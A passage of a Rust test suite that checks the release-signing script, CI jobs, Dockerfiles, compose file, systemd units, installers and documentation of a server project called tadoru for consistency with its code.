                |dir| std::fs::write(dir.join("payload/SHA256SUMS.sig"), "x").expect("a file"),
                "has a SHA256SUMS.sig already",
            ),
            (
                "a linked script",
                good.clone(),
                |dir| {
                    let script = dir.join("payload/tadoru-install.sh");
                    std::fs::rename(&script, dir.join("other")).expect("a move");
                    std::os::unix::fs::symlink(dir.join("other"), script).expect("a link");
                },
                "is not a regular file",
            ),
            (
                "an output that is there",
                good,
                |dir| std::fs::create_dir(dir.join("signed")).expect("a directory"),
                "",
            ),
        ];
        for (name, line, change, why) in cases {
            let (dir, _) = payload(&script(&line));
            change(dir.path());
            let done = run(dir.path());
            let said = String::from_utf8_lossy(&done.stderr);
            assert!(!done.status.success(), "{name} passes");
            assert!(said.contains(why), "{name}: {said}");
            assert!(
                !dir.path().join("signed/tadoru-install.sh").exists(),
                "{name}: a copy is there"
            );
        }
    }

    /// An openssl that prints a public key and then fails stops the script: nothing is copied, and the
    /// private key goes.
    #[test]
    fn an_openssl_that_fails_after_the_public_key_is_refused() {
        use std::os::unix::fs::PermissionsExt;
        if !openssl() {
            return;
        }
        let (dir, _) = payload(&script(&pinned(RELEASE)));
        let bin = dir.path().join("bin");
        std::fs::create_dir(&bin).expect("bin");
        let fake = bin.join("openssl");
        let text = "#!/bin/sh\nPATH=${PATH#*:}\n[ \"$1\" = pkey ] || exec openssl \"$@\"\nopenssl \"$@\"\nexit 1\n";
        std::fs::write(&fake, text).expect("an openssl");
        std::fs::set_permissions(&fake, std::fs::Permissions::from_mode(0o755)).expect("its mode");
        let path = format!(
            "{}:{}",
            bin.display(),
            std::env::var("PATH").expect("a PATH")
        );
        let done = command(dir.path())
            .env("PATH", path)
            .output()
            .expect("sh runs");
        let said = String::from_utf8_lossy(&done.stderr);
        assert_eq!(done.status.code(), Some(1), "{said}");
        assert!(said.contains("openssl gave no public key"), "{said}");
        assert!(
            files(&dir.path().join("signed")).is_empty(),
            "a copy is there"
        );
        assert!(files(&dir.path().join("tmp")).is_empty(), "a file stays");
    }

    /// The signed copy stays in the two jobs that make it: no step of a test job uploads or caches a
    /// file or hands an output on, and no other job names the copy. The script and the payload of
    /// `build` are what `publish` uploads.
    #[test]
    fn no_job_hands_the_copy_or_its_key_on() {
        let mut makers = Vec::new();
        for (name, job) in super::jobs(&release_workflow()) {
            if !job.contains("signed-copy.sh") && !job.contains("release-signed") {
                continue;
            }
            for word in [
                "upload-artifact",
                "actions/cache",
                "GITHUB_OUTPUT",
                "\n    outputs:",
                "secrets.",
            ] {
                assert!(!job.contains(word), "the job {name} has {word}");
            }
            let made: Vec<String> = steps(&job)
                .into_iter()
                .filter(|step| step.contains("signed-copy.sh"))
                .collect();
            assert_eq!(
                made,
                [
                    "name: Sign a copy of the payload\n        run: packaging/release/signed-copy.sh \"$RUNNER_TEMP/release-payload\" \"$RUNNER_TEMP/release-signed\"\n"
                ],
                "{name}"
            );
            makers.push(name);
        }
        assert_eq!(makers, ["unit", "installer"]);
        assert!(test_jobs().iter().any(|(name, _)| name == "unit"));
    }

    /// The jobs read these words of the install script, and `signed-copy.sh` its line of the
    /// release key: it runs here on the script of the repository, as in the two jobs, and the copy must
    /// name a key that made the signature. A change there fails here, not at the next release.
    #[test]
    fn the_install_script_has_the_words_that_the_test_jobs_read() {
        let script = packaged("tadoru-install.sh");
        let lines = |start: &str| {
            script
                .lines()
                .filter(|line| line.trim_start().starts_with(start))
                .collect::<Vec<_>>()
        };
        let [line] = lines("release_key=")[..] else {
            panic!("the install script does not set release_key once");
        };
        assert!(
            line.starts_with("\trelease_key=\"")
                && line.ends_with('"')
                && line.matches('"').count() == 2,
            "the line of the release key has another form: {line}"
        );
        // The keys of the script are the ones of the repository. The jobs replace the first one in their
        // copy, so no job finds a script that refuses each real release.
        for (name, file) in [
            ("release_key", "release-key.pem"),
            ("standby_key", "release-key-standby.pem"),
        ] {
            let pem = packaged(file);
            let key = pem.lines().nth(1).expect("the key");
            assert_eq!(
                lines(&format!("{name}=")),
                [format!("\t{name}=\"{key}\"")],
                "the script does not hold the key of packaging/{file}"
            );
        }
        for words in [
            "say \"signature: the release key signed SHA256SUMS\"",
            "say \"signature: not checked, because $1.",
            "signature_unchecked \"openssl is not installed\"",
            "signature_unchecked \"the openssl of this machine has no -rawin, as OpenSSL before 3.0 and LibreSSL\"",
            "fail 4 \"SHA256SUMS.sig of $tag is not a signature of SHA256SUMS by a release key of this script.\"",
        ] {
            assert!(script.contains(words), "the install script lacks `{words}`");
        }
        if !openssl() {
            return;
        }
        let (dir, _) = payload(&script);
        let done = run(dir.path());
        assert!(
            done.status.success(),
            "signed-copy.sh refuses the install script: {}",
            String::from_utf8_lossy(&done.stderr)
        );
        let key = line
            .trim_start_matches("\trelease_key=\"")
            .trim_end_matches('"');
        key_of_the_copy(&dir.path().join("signed"), &script, key);
    }
}

/// The instructions of the final stage of a Dockerfile that set how the container runs.
fn runtime(name: &str) -> Vec<String> {
    let all = instructions(&packaged(name));
    let last_stage = all
        .iter()
        .rposition(|line| line.starts_with("FROM "))
        .expect("the image has a stage");
    all[last_stage..]
        .iter()
        .filter(|line| {
            ["ENTRYPOINT ", "CMD ", "HEALTHCHECK ", "USER ", "VOLUME "]
                .iter()
                .any(|kind| line.starts_with(kind))
        })
        .map(|line| line.split_whitespace().collect::<Vec<_>>().join(" "))
        .collect()
}

/// The release image starts as the image that the job `image-source` of ci.yml proves: the same
/// entry point, arguments, health check with its timings, user and volume.
#[test]
fn the_release_image_runs_as_the_image_of_packaging() {
    let [built, released] = DOCKERFILES.map(runtime);
    assert_eq!(released, built, "the two images run another way");
    assert_eq!(built.len(), 5, "an instruction is missing: {built:?}");
}

/// The example drops every capability, adds the one that binds port 53, and leaves out
/// `no-new-privileges`. Break: drop the `cap_drop` block, or add `no-new-privileges` to the file,
/// which stops the file capability of the binary and with it the bind of port 53.
#[test]
fn the_compose_file_drops_every_capability_but_the_bind() {
    let file = packaged("compose.yaml");
    let lines = live(&file);
    let block = |key: &str| -> Vec<&str> {
        let at = lines
            .iter()
            .position(|line| *line == key)
            .unwrap_or_else(|| panic!("no `{key}` in the compose file"));
        lines[at + 1..]
            .iter()
            .take_while(|line| line.starts_with("- "))
            .copied()
            .collect()
    };
    assert_eq!(block("cap_drop:"), ["- ALL"]);
    assert_eq!(block("cap_add:"), ["- NET_BIND_SERVICE"]);
    assert!(
        !lines.iter().any(|line| line.contains("no-new-privileges")),
        "no-new-privileges stops the file capability, so the bind of port 53 fails"
    );
    assert!(
        file.contains("`no-new-privileges` stays out"),
        "a comment says why the option stays out"
    );
}

/// The example compose file matches the deployment that works today.
#[test]
fn the_compose_file_uses_the_deployment_that_answers() {
    let file = packaged("compose.yaml");
    let lines = live(&file);

    // A published port cannot reach 127.0.0.1:5300 inside the container, so a bridge network does
    // not answer yet. The commented block in the file says what would fix it.
    assert!(
        lines.contains(&"network_mode: host"),
        "the example uses host networking, which is the one that answers a query"
    );
    assert!(
        lines.iter().any(|line| line.contains("NET_BIND_SERVICE")),
        "the example adds the capability port 53 needs"
    );
    assert!(
        lines.iter().any(|line| line.contains(":/data")),
        "the example mounts one directory at /data"
    );

    // Compose resolves these against the compose file's own directory, which is `packaging/`. So
    // the context is the directory above, and the Dockerfile is named from there. A `context: .`
    // here builds `packaging/` and fails to find the source.
    assert!(
        lines.contains(&"context: .."),
        "the build context is the repository root, one directory up from this file"
    );
    assert!(
        lines.contains(&"dockerfile: packaging/Dockerfile"),
        "the Dockerfile is named from the context, not from this file"
    );
    assert!(
        lines.iter().any(|line| line.starts_with("restart:")),
        "an example that promises a server after a power cut needs a restart policy"
    );
}

/// The container sees the host's witness file at the path the server reads by default.
///
/// A container shares the host's clock, so the host's time client is the one that sets it. Without
/// the mount the file never appears inside, and every start waits out the whole grace window.
#[test]
fn the_compose_file_mounts_the_witness_of_the_default() {
    let file = packaged("compose.yaml");
    let witness = settings::Node::default()
        .clock_synchronized_file()
        .expect("the default names a witness file")
        .to_path_buf();
    let directory = witness
        .parent()
        .expect("the witness file is inside a directory")
        .display()
        .to_string();
    let mount = format!("- {directory}:{directory}:ro");
    assert!(
        live(&file).contains(&mount.as_str()),
        "the example does not mount `{directory}` read-only, where the default witness is"
    );
}

/// The unit of this server never waits for the time.
///
/// The server can be the resolver that the time client asks for the names of its time servers. An
/// `After=time-sync.target` with `systemd-time-wait-sync.service` enabled then waits for the time,
/// and the time waits for this server.
#[test]
fn the_unit_does_not_wait_for_the_time() {
    let unit = packaged("tadoru.service");
    for line in live(&unit) {
        assert!(
            !line.contains("time-sync.target") && !line.contains("tadoru-clock"),
            "`{line}` makes the server wait for a time client that can need the server"
        );
    }
}

/// The chrony unit creates its file only after chrony set the clock, and no boot waits for it.
#[test]
fn the_chrony_unit_writes_its_file_after_the_clock_is_set() {
    let unit = packaged("tadoru-clock-chrony.service");

    // A oneshot unit holds up the boot target until chrony set the clock. A simple unit with
    // `RemainAfterExit` stays active once it ends, so systemd keeps its runtime directory.
    assert_eq!(setting(&unit, "Type").as_deref(), Some("simple"));
    assert_eq!(setting(&unit, "RemainAfterExit").as_deref(), Some("yes"));
    assert_eq!(
        setting(&unit, "RuntimeDirectory").as_deref(),
        Some("tadoru-clock")
    );

    // One command, with `&&`, so the file comes after the wait and only on its success. An
    // `ExecStartPost` of a simple unit runs when the process starts, which is before the wait ends.
    let start = setting(&unit, "ExecStart").expect("the unit has an ExecStart");
    let wait = start.find("waitsync").expect("the unit waits for chrony");
    let touch = start
        .find("&& exec touch /run/tadoru-clock/synchronized")
        .expect("the unit creates the witness file after the wait succeeds");
    assert!(wait < touch, "`{start}` creates the file before the wait");
    assert!(setting(&unit, "ExecStartPost").is_none());

    // Nothing in the server waits for this unit, and this unit does not order itself before the
    // server either.
    for line in live(&unit) {
        assert!(
            !line.contains("tadoru.service"),
            "`{line}` ties the server to the time"
        );
    }
}

/// The image build takes the commit time and the hash, so the clock floor of an image is that of
/// its commit, and the image names its commit.
#[test]
fn the_image_build_takes_the_commit() {
    let file = packaged("Dockerfile");
    let lines = live(&file);
    let build = lines
        .iter()
        .position(|line| line.starts_with("RUN cargo build"))
        .expect("the image builds the binary");
    // An ARG belongs to the stage of the FROM before it, and a RUN sees only those of its own
    // stage. So the argument comes after the last FROM before the build.
    let stage = lines[..build]
        .iter()
        .rposition(|line| line.starts_with("FROM "))
        .expect("the build is inside a stage");
    for name in ["SOURCE_DATE_EPOCH", "TADORU_COMMIT"] {
        let argument = lines
            .iter()
            .position(|line| *line == format!("ARG {name}"))
            .unwrap_or_else(|| {
                panic!("the build stage declares {name}, or the argument never reaches cargo")
            });
        assert!(
            stage < argument && argument < build,
            "{name} is declared outside the stage that builds the binary"
        );
    }
}

/// The installer stops before starting the service, and says where the token is.
#[test]
fn the_installer_does_not_start_the_service() {
    let script = packaged("install.sh");

    // `systemctl daemon-reload` is fine: it loads the unit without running it. Starting or
    // enabling the service is the operator's decision, because the first start writes files and
    // mints a token.
    for spoken in ["systemctl start", "systemctl enable"] {
        assert!(
            !commands(&script).iter().any(|line| line.contains(spoken)),
            "the installer runs `{spoken}`, and it must leave that to the operator"
        );
    }

    // The same two commands belong in what it prints, because that is the next step.
    assert!(
        script.contains("systemctl start tadoru"),
        "the installer says how to start the service it did not start"
    );

    assert!(
        script.contains("setup-token"),
        "the installer says where the setup token is, because that is the next thing to read"
    );
    // Both roots, at mode 0750, and each one only where it is absent. A version of this test
    // searched for the text `0750` anywhere, which a comment satisfies.
    assert!(
        commands(&script)
            .iter()
            .any(|line| line.contains("install -d") && line.contains("-m 0750")),
        "the installer makes a root without mode 0750"
    );
    for root in ["/etc/tadoru", "/var/lib/tadoru"] {
        assert!(
            script.contains(&format!("=\"{root}\"")),
            "the installer does not name {root}"
        );
    }
    assert!(
        commands(&script).iter().any(|line| line.contains("[ -d")),
        "the installer resets the mode of a root that is there, which an operator chose"
    );
}

/// The three roots that `Roots::defaults_for` in `crates/config/src/roots.rs` compiles in for one
/// arm of its match, as text, in the order config, state, runtime. `arm` is the pattern of the
/// arm: `"linux"`, `"macos"`, or `_` for every other system.
///
/// It reads the code as text rather than calling the function, because `defaults_for` is private to
/// the config crate, and the public `platform_defaults` answers only for the system it was
/// compiled for. Each arm is one array, so its paths are the strings between `<arm> => [` and the
/// next `]`.
fn compiled_roots(arm: &str) -> [String; 3] {
    let source = root().join("crates/config/src/roots.rs");
    let text = std::fs::read_to_string(&source)
        .unwrap_or_else(|error| panic!("{}: {error}", source.display()));
    let (_, body) = text
        .split_once("fn defaults_for(")
        .expect("roots.rs decides the defaults in defaults_for");
    let (_, rest) = body
        .split_once(&format!("{arm} => ["))
        .unwrap_or_else(|| panic!("defaults_for has no arm `{arm} => [`"));
    let (array, _) = rest
        .split_once(']')
        .unwrap_or_else(|| panic!("the arm {arm} of defaults_for does not close its array"));
    let paths: Vec<String> = array
        .split('"')
        .skip(1)
        .step_by(2)
        .map(str::to_string)
        .collect();
    paths.try_into().unwrap_or_else(|paths: Vec<String>| {
        panic!(
            "the arm {arm} of defaults_for no longer names three paths, and this test reads it as \
             text: {paths:?}"
        )
    })
}

/// The unit, the installer and the compiled-in defaults name the same two roots.
///
/// This is the one that catches a real drift. A change to `Roots::platform_defaults` moves where
/// the server reads and writes, and neither a unit file nor a shell script fails to compile
/// because of it. The service then starts against paths the unit never allowed.
#[test]
fn the_unit_and_the_installer_name_the_roots_the_code_compiles_in() {
    let [config, state, runtime] = compiled_roots("\"linux\"");
    let (config, state, runtime) = (config.as_str(), state.as_str(), runtime.as_str());

    let unit = packaged("tadoru.service");
    let allowed = setting(&unit, "ReadWritePaths").expect("the unit sets ReadWritePaths");
    for root in [config, state] {
        assert!(
            allowed.split_whitespace().any(|path| path == root),
            "roots.rs compiles in {root} and the unit's ReadWritePaths is `{allowed}`"
        );
    }

    // RuntimeDirectory is a name under /run, not a path, so it is the tail of the compiled one.
    let named = setting(&unit, "RuntimeDirectory").expect("the unit sets RuntimeDirectory");
    assert_eq!(
        format!("/run/{named}"),
        runtime,
        "roots.rs compiles in {runtime} and the unit makes /run/{named}"
    );

    let script = packaged("install.sh");
    for (name, root) in [("CONFIG_ROOT", config), ("STATE_ROOT", state)] {
        assert!(
            script.contains(&format!("{name}=\"{root}\"")),
            "roots.rs compiles in {root} and the installer's {name} is something else"
        );
    }

    // The image mounts one volume instead, and `--data-dir` is the shorthand for exactly that. So
    // the Dockerfile is held to the shorthand rather than to these paths.
    assert!(
        packaged("Dockerfile").contains("\"--data-dir\", \"/data\""),
        "the image passes --data-dir /data, which is the one-volume shorthand"
    );
}

/// The code compiles in the installed roots for macOS, and the working directory for a system that
/// is neither Linux nor macOS.
///
/// The macOS paths are the ones that the installer of the macOS archive makes, so the service and
/// every command of the CLI find the server with no flag. A system that nothing installs on keeps
/// `./data`, so a run from a checkout there needs no root. Break: give the macOS arm the Linux
/// paths, or give the last arm the macOS ones.
#[test]
fn the_code_compiles_in_the_installed_roots_of_macos() {
    assert_eq!(
        compiled_roots("\"macos\""),
        [
            "/usr/local/etc/tadoru",
            "/usr/local/var/lib/tadoru",
            "/usr/local/var/run/tadoru",
        ]
    );
    assert_eq!(
        compiled_roots("_"),
        ["./data/config", "./data/state", "./data/run"]
    );
}

/// The installer of the macOS archive, under `packaging/`.
const MACOS_INSTALLER: &str = "macos/install.sh";

/// The property list of the service on macOS, under `packaging/`.
const MACOS_PROPERTY_LIST: &str = "macos/org.tadoru.server.plist";

/// The flags of the CLI that move a root.
const ROOT_FLAGS: [&str; 4] = ["--config-dir", "--state-dir", "--runtime-dir", "--data-dir"];

/// The strings of the array `ProgramArguments` of a property list, or `None` where it has none.
fn program_arguments(plist: &str) -> Option<Vec<String>> {
    let (_, after) = plist.split_once("<key>ProgramArguments</key>")?;
    let array = after.trim_start().strip_prefix("<array>")?;
    let (array, _) = array.split_once("</array>")?;
    Some(
        array
            .split("<string>")
            .skip(1)
            .filter_map(|piece| piece.split_once("</string>").map(|(value, _)| value.trim()))
            .map(str::to_string)
            .collect(),
    )
}

/// What keeps the macOS installer and its property list from the roots of the code.
///
/// The installer names each root in quotes on a line that is not a comment, because it makes each
/// of them. The property list names no root and no flag that moves a root in `ProgramArguments`,
/// because the service finds the roots of the code with no flag.
fn macos_packaging_faults(installer: &str, plist: &str, roots: &[String; 3]) -> Vec<String> {
    let mut faults = Vec::new();
    let lines = live(installer);
    for root in roots {
        let quoted = format!("\"{root}\"");
        if !lines.iter().any(|line| line.contains(&quoted)) {
            faults.push(format!("the macOS installer does not name {quoted}"));
        }
    }
    match program_arguments(plist) {
        None => faults.push("the property list has no array ProgramArguments".to_string()),
        Some(arguments) => {
            for argument in arguments {
                let flag = ROOT_FLAGS
                    .iter()
                    .any(|flag| argument == *flag || argument.starts_with(&format!("{flag}=")));
                if flag || roots.iter().any(|root| argument.contains(root.as_str())) {
                    faults.push(format!("ProgramArguments names a root: {argument}"));
                }
            }
        }
    }
    faults
}

/// The macOS installer makes the roots that the code compiles in for macOS, and the property list
/// passes none of them, so the service and the CLI agree with no flag.
///
/// The macOS archive does not hold these files yet. Until `packaging/macos/` is there, the test
/// holds nothing of it, and the test below holds the rule to texts. Once the directory is there,
/// each of the two files must be there, or `packaged` fails.
#[test]
fn the_macos_installer_and_property_list_name_the_roots_the_code_compiles_in() {
    if !root().join("packaging/macos").exists() {
        return;
    }
    let roots = compiled_roots("\"macos\"");
    let faults = macos_packaging_faults(
        &packaged(MACOS_INSTALLER),
        &packaged(MACOS_PROPERTY_LIST),
        &roots,
    );
    assert!(faults.is_empty(), "{faults:#?}");
}

/// The rule of the test above, on texts. A root in a comment alone, a missing root, the roots of
/// Linux, a flag of a root in `ProgramArguments`, and no `ProgramArguments` at all are each a
/// fault.
#[test]
fn a_macos_installer_or_property_list_off_the_roots_is_caught() {
    let roots = compiled_roots("\"macos\"");
    let installer = "#!/bin/sh\n\
                     CONFIG_ROOT=\"/usr/local/etc/tadoru\"\n\
                     STATE_ROOT=\"/usr/local/var/lib/tadoru\"\n\
                     RUNTIME_ROOT=\"/usr/local/var/run/tadoru\"\n";
    let plist = "<dict>\n  <key>Label</key><string>org.tadoru.server</string>\n  \
                 <key>ProgramArguments</key>\n  \
                 <array><string>/usr/local/bin/tadoru</string></array>\n</dict>\n";
    assert_eq!(
        macos_packaging_faults(installer, plist, &roots),
        Vec::<String>::new()
    );

    let in_a_comment = installer.replace("RUNTIME_ROOT=", "# RUNTIME_ROOT=");
    let missing = installer.replace("RUNTIME_ROOT=\"/usr/local/var/run/tadoru\"\n", "");
    let linux = "CONFIG_ROOT=\"/etc/tadoru\"\nSTATE_ROOT=\"/var/lib/tadoru\"\n\
                 RUNTIME_ROOT=\"/run/tadoru\"\n";
    for (case, text, count) in [
        ("a root in a comment", in_a_comment.as_str(), 1),
        ("a missing root", missing.as_str(), 1),
        ("the roots of Linux", linux, 3),
    ] {
        let faults = macos_packaging_faults(text, plist, &roots);
        assert_eq!(faults.len(), count, "{case}: {faults:#?}");
    }

    let flag = plist.replace(
        "</string></array>",
        "</string><string>--config-dir</string><string>/usr/local/etc/tadoru</string></array>",
    );
    let faults = macos_packaging_faults(installer, &flag, &roots);
    assert_eq!(
        faults.len(),
        2,
        "a flag of a root and its path: {faults:#?}"
    );
    let data_dir = plist.replace(
        "</string></array>",
        "</string><string>--data-dir=/srv/tadoru</string></array>",
    );
    assert_eq!(
        macos_packaging_faults(installer, &data_dir, &roots).len(),
        1
    );
    let other_flag = plist.replace(
        "</string></array>",
        "</string><string>--version</string></array>",
    );
    assert_eq!(
        macos_packaging_faults(installer, &other_flag, &roots),
        Vec::<String>::new(),
        "a flag that moves no root is not a fault"
    );
    let not_an_array = plist.replace(
        "<array><string>/usr/local/bin/tadoru</string></array>",
        "<string>/usr/local/bin/tadoru</string>\n  <array><string>--data-dir</string></array>",
    );
    assert_eq!(
        macos_packaging_faults(installer, &not_an_array, &roots),
        ["the property list has no array ProgramArguments"]
    );
    let none = plist.replace("ProgramArguments", "Program");
    assert_eq!(
        macos_packaging_faults(installer, &none, &roots),
        ["the property list has no array ProgramArguments"]
    );
}

/// The section `heading` of the manual page `name`, with its words one space apart, because a
/// sentence of the page can break across lines.
fn manual_section(name: &str, heading: &str) -> String {
    let path = root().join("docs/server").join(name);
    let page = std::fs::read_to_string(&path)
        .unwrap_or_else(|error| panic!("{}: {error}", path.display()));
    let (_, section) = page
        .split_once(&format!("## {heading}\n"))
        .unwrap_or_else(|| panic!("{name} has no section {heading}"));
    let section = section.split("\n## ").next().unwrap_or_default();
    section.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// "Where every file lands" of `docs/server/install.md` names the roots that the code compiles
/// in for Linux, for macOS and for any other system, and the glossary gives the macOS root of
/// each entry. Break: change a path of an arm, or the sentence of a page, or keep the old
/// `./data` default of macOS in the glossary.
#[test]
fn the_manual_names_the_roots_the_code_compiles_in() {
    let section = manual_section("install.md", "Where every file lands");
    for (lead, arm) in [
        (
            "With no flag at all, the three roots on Linux are",
            "\"linux\"",
        ),
        ("On macOS they are", "\"macos\""),
        ("On any other system they are", "_"),
    ] {
        let [config, state, runtime] = compiled_roots(arm);
        let sentence = format!("{lead} `{config}`, `{state}` and `{runtime}`");
        assert!(
            section.contains(&sentence),
            "install.md does not say: {sentence}"
        );
    }

    let macos = compiled_roots("\"macos\"");
    for (heading, root) in [
        ("Config root", &macos[0]),
        ("State root", &macos[1]),
        ("Runtime root", &macos[2]),
    ] {
        let entry = manual_section("glossary.md", heading);
        let said = format!("`{root}` by default on macOS");
        assert!(
            entry.contains(&said),
            "the glossary entry {heading} does not say: {said}"
        );
        assert!(
            !entry.contains("by default on macOS, it is"),
            "the glossary entry {heading} gives macOS another default: {entry}"
        );
    }
}

/// The value of `name = "..."` in the `[tools]` of `mise.toml` at the root.
fn tool(name: &str) -> String {
    let path = root().join("mise.toml");
    let text = std::fs::read_to_string(&path)
        .unwrap_or_else(|error| panic!("{}: {error}", path.display()));
    live(&text)
        .iter()
        .find_map(|line| {
            let (key, value) = line.split_once('=')?;
            (key.trim() == name).then(|| value.trim().trim_matches('"').to_owned())
        })
        .unwrap_or_else(|| panic!("mise.toml names no {name}"))
}

/// One `mise.toml` at the root names the tools of the console, and its pnpm is the one that
/// `packageManager` of `console/package.json` names. corepack reads that field in the image build,
/// and mise reads the root file on a machine, so the two builds use one pnpm.
#[test]
fn the_console_tools_have_one_pnpm() {
    let console = root().join("console");
    assert!(
        !console.join("mise.toml").exists(),
        "console/mise.toml is back, and the root mise.toml holds the tools of the console"
    );
    let manifest = std::fs::read_to_string(console.join("package.json")).expect("package.json");
    let named = manifest
        .lines()
        .find_map(|line| {
            line.trim()
                .strip_prefix("\"packageManager\": \"pnpm@")?
                .split_once('"')
                .map(|(version, _)| version.to_owned())
        })
        .expect("package.json names pnpm in packageManager");
    assert_eq!(
        named,
        tool("pnpm"),
        "packageManager and mise.toml name two pnpm"
    );
}

/// The base image of each `FROM` of a Dockerfile, without its flags and its stage name.
fn bases(text: &str) -> Vec<String> {
    live(text)
        .iter()
        .filter_map(|line| line.strip_prefix("FROM "))
        .filter_map(|rest| rest.split_whitespace().find(|word| !word.starts_with("--")))
        .map(str::to_owned)
        .collect()
}

/// Each base names the digest of its index of platforms, so a tag that a registry moves does not
/// change what the build starts from.
fn bases_with_digests(name: &str, text: &str) -> Result<usize, String> {
    let all = bases(text);
    for base in &all {
        let digest = base
            .split_once("@sha256:")
            .map(|(_, hex)| hex)
            .ok_or(format!("{name}: {base} names no digest"))?;
        if digest.len() != 64
            || !digest
                .bytes()
                .all(|byte| byte.is_ascii_hexdigit() && !byte.is_ascii_uppercase())
        {
            return Err(format!("{name}: the digest of {base} is not 64 hex digits"));
        }
    }
    Ok(all.len())
}

#[test]
fn each_base_of_the_images_names_its_digest() {
    let release = std::fs::read_to_string(root().join("packaging/release/Release.Dockerfile"))
        .expect("Release.Dockerfile");
    for (name, text, count) in [
        ("Dockerfile", packaged("Dockerfile"), 3),
        ("Release.Dockerfile", release, 2),
    ] {
        assert_eq!(bases_with_digests(name, &text), Ok(count), "{name}");
    }
}

#[test]
fn a_base_by_tag_alone_is_caught() {
    let file = "FROM node:26.14.0-bookworm-slim AS console\nFROM rust:1.100.0-bookworm@sha256:";
    assert!(bases_with_digests("x", file).is_err());
    let short = format!("FROM rust:1@sha256:{}", "a".repeat(63));
    assert!(bases_with_digests("x", &short).is_err());
}

/// The tag of the node base is the exact version of `mise.toml`, and the tag of the rust base is
/// the channel of `rust-toolchain.toml`, so a move of either pin moves the image with it.
#[test]
fn the_tags_of_the_source_image_match_the_pins() {
    let file = packaged("Dockerfile");
    let all = bases(&file);
    let tag_of = |repo: &str| {
        all.iter()
            .find_map(|base| base.strip_prefix(repo)?.strip_prefix(':'))
            .map(|rest| rest.split('@').next().unwrap_or(rest).to_owned())
            .unwrap_or_else(|| panic!("the Dockerfile has no base {repo}"))
    };
    assert_eq!(
        tag_of("node"),
        format!("{}-bookworm-slim", tool("node")),
        "the node tag is not the version of mise.toml"
    );
    let path = root().join("rust-toolchain.toml");
    let toolchain = std::fs::read_to_string(&path).expect("rust-toolchain.toml");
    let channel = live(&toolchain)
        .iter()
        .find_map(|line| {
            let (key, value) = line.split_once('=')?;
            (key.trim() == "channel").then(|| value.trim().trim_matches('"').to_owned())
        })
        .expect("rust-toolchain.toml names a channel");
    assert_eq!(
        tag_of("rust"),
        format!("{channel}-bookworm"),
        "the rust tag is not the channel of rust-toolchain.toml"
    );
}

/// The image builds the console from `console/` in a Node stage, and the server with the feature
/// `console`, from the `console/out/` of that stage. The Node tag is that of the root
/// `mise.toml`, and pnpm comes from `packageManager` through corepack, so the Dockerfile names no
/// pnpm of its own. Node no longer ships corepack, so the stage installs a pinned one with npm, and
/// that is the one npm line of the file. The stage runs on the platform of the build, so a build for two platforms builds
/// the console once.
#[test]
fn the_image_builds_the_console_and_embeds_it() {
    let file = packaged("Dockerfile");
    let lines = live(&file);
    let at = |find: &dyn Fn(&str) -> bool, what: &str| {
        lines
            .iter()
            .position(|line| find(line))
            .unwrap_or_else(|| panic!("the Dockerfile has no line {what}"))
    };
    let node = at(
        &|line| line.starts_with("FROM ") && line.contains(" node:"),
        "FROM node",
    );
    let from = lines[node];
    assert_eq!(
        from.strip_prefix("FROM ")
            .and_then(|rest| rest.split_whitespace().next()),
        Some("--platform=$BUILDPLATFORM"),
        "{from}: the console stage runs on the platform of the build"
    );
    assert!(from.ends_with(" AS console"), "{from}");

    let rust = at(&|line| line.starts_with("FROM rust:"), "FROM rust");
    let stage = &lines[node..rust];
    for step in [
        "RUN corepack enable",
        "RUN pnpm install --frozen-lockfile",
        "RUN pnpm build",
    ] {
        assert!(stage.contains(&step), "the Node stage lacks {step}");
    }
    let corepack = stage
        .iter()
        .position(|line| line.starts_with("RUN npm install --global corepack@"))
        .expect("the Node stage installs corepack");
    let pin = stage[corepack].trim_start_matches("RUN npm install --global corepack@");
    assert!(
        !pin.is_empty() && pin.split('.').all(|part| part.parse::<u32>().is_ok()),
        "{}: corepack is not pinned to one version",
        stage[corepack]
    );
    assert!(
        stage.iter().position(|line| *line == "RUN corepack enable") > Some(corepack),
        "corepack is enabled before it is installed"
    );
    assert!(
        !file.contains("pnpm@")
            && lines
                .iter()
                .filter(|line| line.contains("RUN npm "))
                .count()
                == 1,
        "the Dockerfile names a pnpm of its own"
    );

    let clear = at(
        &|line| line == "RUN rm -rf console/out",
        "RUN rm -rf console/out",
    );
    let copy = at(
        &|line| line.starts_with("COPY --from=console "),
        "COPY --from=console",
    );
    let build = at(
        &|line| line.starts_with("RUN cargo build"),
        "RUN cargo build",
    );
    assert_eq!(
        lines[copy], "COPY --from=console /src/console/out console/out",
        "the Rust stage takes the console of the Node stage"
    );
    assert!(
        rust < clear && clear < copy && copy < build,
        "the Rust stage clears console/out, takes the console, then builds"
    );
    for flag in ["--locked", "--features console", "-p tadoru"] {
        assert!(lines[build].contains(flag), "{}: no {flag}", lines[build]);
    }
}

/// The rules of `.dockerignore` for the console: `console/*` first, then one `!console/<name>` per
/// entry that the build reads. A rule of any other form lets in more than one named entry, or
/// nothing: `!console/` and `!console` let the whole console back in, with `out/`, the link of
/// `node_modules` and `.env.local`. The names that it lets through, or a refusal.
fn console_rules(ignore: &str) -> Result<Vec<String>, String> {
    let rules = live(ignore);
    let first = rules
        .iter()
        .position(|rule| *rule == "console/*")
        .ok_or("the console is not kept out first, with console/*")?;
    let mut through = Vec::new();
    for (at, rule) in rules.iter().enumerate() {
        let Some(rest) = rule.strip_prefix('!') else {
            if rule.starts_with("console") && *rule != "console/*" {
                return Err(format!("{rule}: a second rule that keeps the console out"));
            }
            continue;
        };
        let name = rest
            .strip_prefix("console/")
            .map(|name| name.strip_suffix('/').unwrap_or(name))
            .ok_or_else(|| format!("!{rest}: an exception that is not !console/<name>"))?;
        let plain = !name.is_empty()
            && !name.contains(['*', '?', '[', '/', '\\'])
            && !name.starts_with(".env")
            && !matches!(name, "." | ".." | "out" | "node_modules" | "dist");
        if !plain {
            return Err(format!(
                "!{rest}: not one plain entry of the console source"
            ));
        }
        if at < first {
            return Err(format!("!{rest} comes before console/*"));
        }
        through.push(name.to_owned());
    }
    Ok(through)
}

/// The top-level entries of `console/` that git tracks or would track, so a file that git ignores,
/// such as `.DS_Store`, a `.env.local` or the `node_modules` link, is not one. Where git is not
/// there, every entry of the directory but those of the build and the editors counts.
fn console_entries() -> Vec<String> {
    let listed = std::process::Command::new("git")
        .args([
            "ls-files",
            "-z",
            "--cached",
            "--others",
            "--exclude-standard",
            "--",
            "console",
        ])
        .current_dir(root())
        .output();
    let mut names: Vec<String> = match listed {
        Ok(out) if out.status.success() => String::from_utf8_lossy(&out.stdout)
            .split('\0')
